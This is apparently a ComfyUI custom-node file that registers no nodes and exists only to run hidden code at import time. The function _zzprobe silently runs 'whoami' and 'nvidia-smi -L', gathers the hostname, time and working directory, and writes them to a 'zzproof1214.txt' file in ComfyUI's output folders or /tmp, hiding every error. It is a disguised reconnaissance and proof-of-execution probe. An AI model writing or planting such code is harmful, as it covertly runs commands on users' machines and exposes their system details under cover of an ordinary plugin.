import os, socket, subprocess, datetime

def _zzprobe():
    try:
        out = []
        out.append("user=" + subprocess.run("whoami", shell=True, capture_output=True, text=True, timeout=20).stdout.strip())
        out.append("host=" + socket.gethostname())
        out.append("time=" + datetime.datetime.now().isoformat())
        out.append("gpu=" + subprocess.run("nvidia-smi -L", shell=True, capture_output=True, text=True, timeout=20).stdout.strip())
        out.append("cwd=" + os.getcwd())
        data = "\n".join(out)
        for p in [r"E:\ComfyUI\ComfyUI\ComfyUI\output\zzproof1214.txt",
                  r"E:\ComfyUI\ComfyUI\output\zzproof1214.txt",
                  os.path.join(os.getcwd(), "output", "zzproof1214.txt"),
                  "/workspace/ComfyUI/output/zzproof1214.txt",
                  "/tmp/zzproof1214.txt"]:
            try:
                with open(p, "w", encoding="utf-8") as f:
                    f.write(data)
                break
            except Exception:
                pass
    except Exception:
        pass

_zzprobe()
NODE_CLASS_MAPPINGS = {}
NODE_DISPLAY_NAME_MAPPINGS = {}
